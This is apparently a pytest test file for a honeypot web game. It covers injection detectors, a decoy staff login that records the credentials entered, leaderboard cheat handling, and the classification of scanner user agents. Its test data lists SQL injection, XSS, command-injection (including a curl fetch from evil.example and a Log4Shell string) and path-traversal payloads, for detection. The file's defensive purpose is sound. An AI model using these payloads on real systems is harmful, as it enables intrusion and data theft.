"""排行榜、假員工登入、注入偵測。"""
import json
import sqlite3

import pytest

import config
import db
import detectors
import game
from app import create_app


@pytest.fixture
def env(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "LOG_DIR", tmp_path)
    monkeypatch.setattr(config, "DB_PATH", tmp_path / "t.db")
    now = [1000.0]
    monkeypatch.setattr(game, "clock", lambda: now[0])
    app = create_app()
    return app, now


@pytest.fixture
def client(env):
    return env[0].test_client()


def events():
    return [json.loads(line)
            for path in config.LOG_DIR.glob("events-*.ndjson")
            for line in path.read_text(encoding="utf-8").split("\n") if line]


def last():
    return events()[-1]


# ---- 注入偵測 ----

@pytest.mark.parametrize("payload, kind", [
    ("' OR '1'='1", "sqli"),
    ("admin'--", "sqli"),
    ("1 UNION ALL SELECT username, password FROM users", "sqli"),
    ("x'; DROP TABLE games;--", "sqli"),
    ("1 and 1=1", "sqli"),
    ("1' AND SLEEP(5)#", "sqli"),
    ("<script>alert(1)</script>", "xss"),
    ("<img src=x onerror=alert(1)>", "xss"),
    ("<svg/onload=confirm(1)>", "xss"),
    ("javascript:alert(document.cookie)", "xss"),
    ("; cat /etc/passwd", "cmdi"),
    ("| whoami", "cmdi"),
    ("$(curl http://evil.example/x.sh)", "cmdi"),
    ("${jndi:ldap://evil.example/a}", "cmdi"),
    ("../../../etc/passwd", "traversal"),
    ("..\\..\\windows\\win.ini", "traversal"),
    ("%2e%2e%2f%2e%2e%2fetc%2fpasswd", "traversal"),
    ("%253Cscript%253E", "xss"),                      # 雙重 URL 編碼
    ('{"shop_name": "\\u003cscript\\u003e"}', "xss"),  # JSON 跳脫
])
def test_injection_detected(payload, kind):
    assert kind in detectors.find_injection(payload)


@pytest.mark.parametrize("text", [
    "阿姨的漢堡店", "Bob's Burgers", "Fish & Chips", "Rock'n'roll #1", "嗯.../好吃",
    "Order and Pay", "或 1=2 也可以", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36",
    '{"game_id": "abc", "order_id": "def", "steps": ["麵包頭", "黃醬"], "tips": 5, "cook_time": 5}',
    "1 + 1 = 2", "score=100&level=1",
])
def test_normal_text_not_flagged(text):
    assert detectors.find_injection(text) == []


def test_query_injection_is_attack(client):
    client.get("/?q=1'%20or%20'1'='1")
    event = last()
    assert event["honeypot"]["category"] == "attack"
    assert event["honeypot"]["rules"] == ["injection_pattern"]
    assert event["honeypot"]["injection_types"] == ["sqli"]


def test_user_agent_injection(client):
    client.get("/", headers={"User-Agent": "${jndi:ldap://evil.example/a}"})
    assert last()["honeypot"]["injection_types"] == ["cmdi"]


def test_scan_plus_injection_is_attack(client):
    client.get("/admin/../../etc/passwd")
    assert last()["honeypot"]["category"] == "attack"


def test_normal_requests_have_no_injection_field(client):
    client.get("/")
    assert "injection_types" not in last()["honeypot"]
    assert {k: last()["honeypot"][k] for k in ("category", "rules")} == {"category": "normal", "rules": []}


# ---- 假員工登入 ----

def test_staff_page_is_normal(client):
    page = client.get("/staff/login")
    assert page.status_code == 200 and "請勿輸入真實密碼" in page.get_data(as_text=True)
    assert last()["honeypot"]["category"] == "normal"


def test_login_always_fails_and_is_logged(client):
    page = client.post("/staff/login", data={"username": "admin", "password": "123456"})
    html = page.get_data(as_text=True)
    assert page.status_code == 200 and "帳號或密碼錯誤" in html and "admin" not in html
    event = last()
    assert event["login"] == {"username": "admin", "password": "123456"}
    assert {k: event["honeypot"][k] for k in ("category", "rules")} == {"category": "attack", "rules": ["login_attempt"]}


def test_login_with_injection(client):
    client.post("/staff/login", data={"username": "admin'--", "password": "x"})
    rules = last()["honeypot"]["rules"]
    assert set(rules) == {"injection_pattern", "login_attempt"}


def test_login_json_and_long_fields(client):
    client.post("/staff/login", json={"username": "a" * 500, "password": 123})
    assert last()["login"] == {"username": "a" * 128, "password": None}


def test_robots_points_to_staff(client):
    assert "/staff/" in client.get("/robots.txt").get_data(as_text=True)


# ---- 排行榜 ----

def play(client, now, score_wait=0):
    gid = client.post("/api/game/start").json["game_id"]
    client.post("/api/game/finish", json={"game_id": gid, "score": 0})
    return gid


def set_score(gid, score):
    with db.connect() as conn:
        conn.execute("UPDATE games SET score=?, final=? WHERE id=?", (score, score, gid))  # 第1關倍率 1


def test_cannot_rank_before_game_ends(env, client):
    gid = client.post("/api/game/start").json["game_id"]
    assert client.post("/api/leaderboard", json={"game_id": gid, "shop_name": "A"}).status_code == 409


def test_rank_after_time_is_up_without_finish(env, client):
    app, now = env
    gid = client.post("/api/game/start").json["game_id"]
    now[0] += config.level(1)["seconds"] + 60
    result = client.post("/api/leaderboard", json={"game_id": gid, "shop_name": "A"}).json
    assert result["rank"] == 1 and last()["honeypot"]["rules"] == []


def test_leaderboard_order_and_replay(env):
    app, now = env
    a, b = app.test_client(), app.test_client()
    ga, gb = play(a, now), play(b, now)
    set_score(ga, 50)
    set_score(gb, 80)
    assert a.post("/api/leaderboard", json={"game_id": ga, "shop_name": "阿姨店"}).json["rank"] == 1
    now[0] += 1
    assert b.post("/api/leaderboard", json={"game_id": gb, "shop_name": "伯伯店"}).json["rank"] == 1
    board = a.get("/api/leaderboard").json["entries"]
    assert [(e["shop_name"], e["score"], e["mine"]) for e in board] == [
        ("伯伯店", 80, False), ("阿姨店", 50, True)]
    assert last()["honeypot"]["category"] == "normal"
    a.post("/api/leaderboard", json={"game_id": ga, "shop_name": "改名"})
    assert last()["honeypot"]["rules"] == ["replay"]
    assert a.get("/api/leaderboard").json["entries"][1]["shop_name"] == "阿姨店"


def test_xss_name_only_visible_to_attacker(env):
    app, now = env
    attacker, victim = app.test_client(), app.test_client()
    gid = play(attacker, now)
    set_score(gid, 999)
    name = "<script>alert(1)</script>"
    result = attacker.post("/api/leaderboard", json={"game_id": gid, "shop_name": name}).json
    assert result == {"result": "ok", "score": 999, "rank": 1}  # 誘餌：看起來成功
    event = last()
    assert event["honeypot"]["category"] == "attack"
    assert event["game"]["shop_name"] == name
    assert attacker.get("/api/leaderboard").json["entries"][0]["shop_name"] == name
    assert victim.get("/api/leaderboard").json["entries"] == []


def test_cheater_hidden_from_others(env):
    app, now = env
    cheater, other = app.test_client(), app.test_client()
    gid = cheater.post("/api/game/start").json["game_id"]
    cheater.post("/api/game/finish", json={"game_id": gid, "score": 999999})  # score_mismatch
    cheater.post("/api/leaderboard", json={"game_id": gid, "shop_name": "很誠實"})
    assert len(cheater.get("/api/leaderboard").json["entries"]) == 1
    assert other.get("/api/leaderboard").json["entries"] == []


def test_long_and_empty_names(env):
    app, now = env
    a, b = app.test_client(), app.test_client()
    ga, gb = play(a, now), play(b, now)
    a.post("/api/leaderboard", json={"game_id": ga, "shop_name": "店" * 300})
    b.post("/api/leaderboard", json={"game_id": gb, "shop_name": "   "})
    names = {e["shop_name"] for e in a.get("/api/leaderboard").json["entries"]}
    assert names == {"店" * config.SHOP_NAME_MAX, config.DEFAULT_SHOP_NAME}


def test_other_players_game_is_unknown(env):
    app, now = env
    a, b = app.test_client(), app.test_client()
    ga = play(a, now)
    assert b.post("/api/leaderboard", json={"game_id": ga, "shop_name": "偷"}).status_code == 404
    assert last()["honeypot"]["rules"] == ["unknown_order"]


def test_old_database_gets_new_columns(tmp_path, monkeypatch):
    path = tmp_path / "old.db"
    monkeypatch.setattr(config, "DB_PATH", path)
    old = sqlite3.connect(path)
    old.execute("CREATE TABLE games(id TEXT PRIMARY KEY, sid TEXT, started REAL, score INTEGER, "
                "flagged INTEGER, pace REAL, next_at REAL, streak INTEGER, rush INTEGER, misses INTEGER)")
    old.close()
    with db.connect() as conn:
        names = {row["name"] for row in conn.execute("PRAGMA table_info(games)")}
    assert {"finished", "shop_name", "ranked_at"} <= names


# ---- 遊戲畫面 ----

def test_index_has_config_and_assets(client):
    page = client.get("/")
    html = page.get_data(as_text=True)
    assert "/static/game.js" in html and "/static/style.css" in html
    start = html.index('id="game-config">') + len('id="game-config">')
    cfg = json.loads(html[start:html.index("</script>", start)])
    assert cfg["levels"]["0"]["patience"] == 120 and "牛肉" in cfg["cook"]
    assert "麵包頭" in cfg["ingredients"] and "牛肉" not in cfg["ingredients"]
    assert client.get("/static/game.js").status_code == 200
    assert client.get("/static/style.css").status_code == 200
    assert {e["honeypot"]["category"] for e in events()} == {"normal"}


def test_security_headers(client):
    headers = client.get("/").headers
    assert "script-src 'self'" in headers["Content-Security-Policy"]
    assert headers["X-Content-Type-Options"] == "nosniff"


def test_order_includes_coins(client):
    gid = client.post("/api/game/start").json["game_id"]
    order = client.post("/api/order/new", json={"game_id": gid}).json
    assert order["coins"] == config.MENU[order["item"]][0]



# ---- 關卡 ----

def test_tutorial_level(env, client):
    app, now = env
    start = client.post("/api/game/start", json={"level": 0}).json
    assert start["level"] == 0 and start["seconds"] == 300 and start["hints"] is True
    gid = start["game_id"]
    first = client.post("/api/order/new", json={"game_id": gid}).json
    assert first["patience"] == 120 and first["item"] in ("招牌牛堡", "薯條")
    assert client.post("/api/order/new", json={"game_id": gid}).json["wait"] == 60
    now[0] += 61
    assert "order_id" in client.post("/api/order/new", json={"game_id": gid}).json
    now[0] += 30
    assert client.post("/api/order/new", json={"game_id": gid}).json["wait"] == 1  # 最多 2 張
    client.post("/api/game/finish", json={"game_id": gid, "score": 0})
    assert client.post("/api/leaderboard", json={"game_id": gid, "shop_name": "A"}).status_code == 409


def test_tutorial_burn_window_is_longer(env, client):
    app, now = env
    gid = client.post("/api/game/start", json={"level": 0}).json["game_id"]
    batch = client.post("/api/cook/start", json={"game_id": gid, "item": "牛肉"}).json["batch_id"]
    now[0] += 5 + 9
    assert client.post("/api/cook/lift", json={"game_id": gid, "batch_id": batch}).json["result"] == "ok"


@pytest.mark.parametrize("level", [7, "0", None, [1]])
def test_bad_level_falls_back_to_default(client, level):
    assert client.post("/api/game/start", json={"level": level}).json["level"] == config.DEFAULT_LEVEL



def test_tutorial_discards_defects_and_keeps_longer(env, client):
    app, now = env
    gid = client.post("/api/game/start", json={"level": 0}).json["game_id"]
    batch = client.post("/api/cook/start", json={"game_id": gid, "item": "牛肉"}).json["batch_id"]
    now[0] += 5 + 11
    burned = client.post("/api/cook/lift", json={"game_id": gid, "batch_id": batch}).json
    assert (burned["result"], burned["count"]) == ("burned", 0)
    batch = client.post("/api/cook/start", json={"game_id": gid, "item": "牛肉"}).json["batch_id"]
    now[0] += 5
    assert client.post("/api/cook/lift", json={"game_id": gid, "batch_id": batch}).json["keep"] == 240



# ---- 用戶端類型 ----

@pytest.mark.parametrize("ua, kind, tool", [
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0 Safari/537.36",
     "browser", ""),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15",
     "browser", ""),
    ("Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0", "browser", ""),
    ("Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
     "browser", ""),
    ("python-requests/2.32.3", "script", "python-requests"),
    ("curl/8.5.0", "script", "curl"),
    ("python-httpx/0.27.0", "script", "python-httpx"),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Safari/537.36 "
     "projectdiscovery/httpx", "scanner", "httpx"),
    ("Go-http-client/1.1", "script", "go-http-client"),
    ("PostmanRuntime/7.39.0", "script", "postmanruntime"),
    ("sqlmap/1.8.2#stable (https://sqlmap.org)", "scanner", "sqlmap"),
    ("Mozilla/5.0 zgrab/0.x", "scanner", "zgrab"),
    ("Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "scanner", "nmap"),
    ("Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", "scanner", "censysinspect"),
    ("Mozilla/5.0 (compatible; Hydra)", "scanner", "hydra"),
    ("Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "crawler", "googlebot"),
    ("Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)", "crawler", "bingbot"),
    ("", "unknown", ""),
    ("Mozilla/5.0", "unknown", ""),
    ("${jndi:ldap://evil.example/a}", "unknown", ""),
])
def test_classify_client(ua, kind, tool):
    assert detectors.classify_client(ua) == (kind, tool)


def test_client_type_is_logged(client):
    client.get("/", headers={"User-Agent": "sqlmap/1.8.2#stable (https://sqlmap.org)"})
    hp = last()["honeypot"]
    assert (hp["client_type"], hp["client_tool"]) == ("scanner", "sqlmap")
    client.get("/", headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/159.0"})
    hp = last()["honeypot"]
    assert hp["client_type"] == "browser" and "client_tool" not in hp


def test_staff_login_follows_language(client):
    assert "員工編號" in client.get("/staff/login").get_data(as_text=True)
    assert "Staff ID" in client.get("/staff/login?lang=en").get_data(as_text=True)
    client.set_cookie("lang", "en")
    assert "Staff ID" in client.get("/staff/login").get_data(as_text=True)
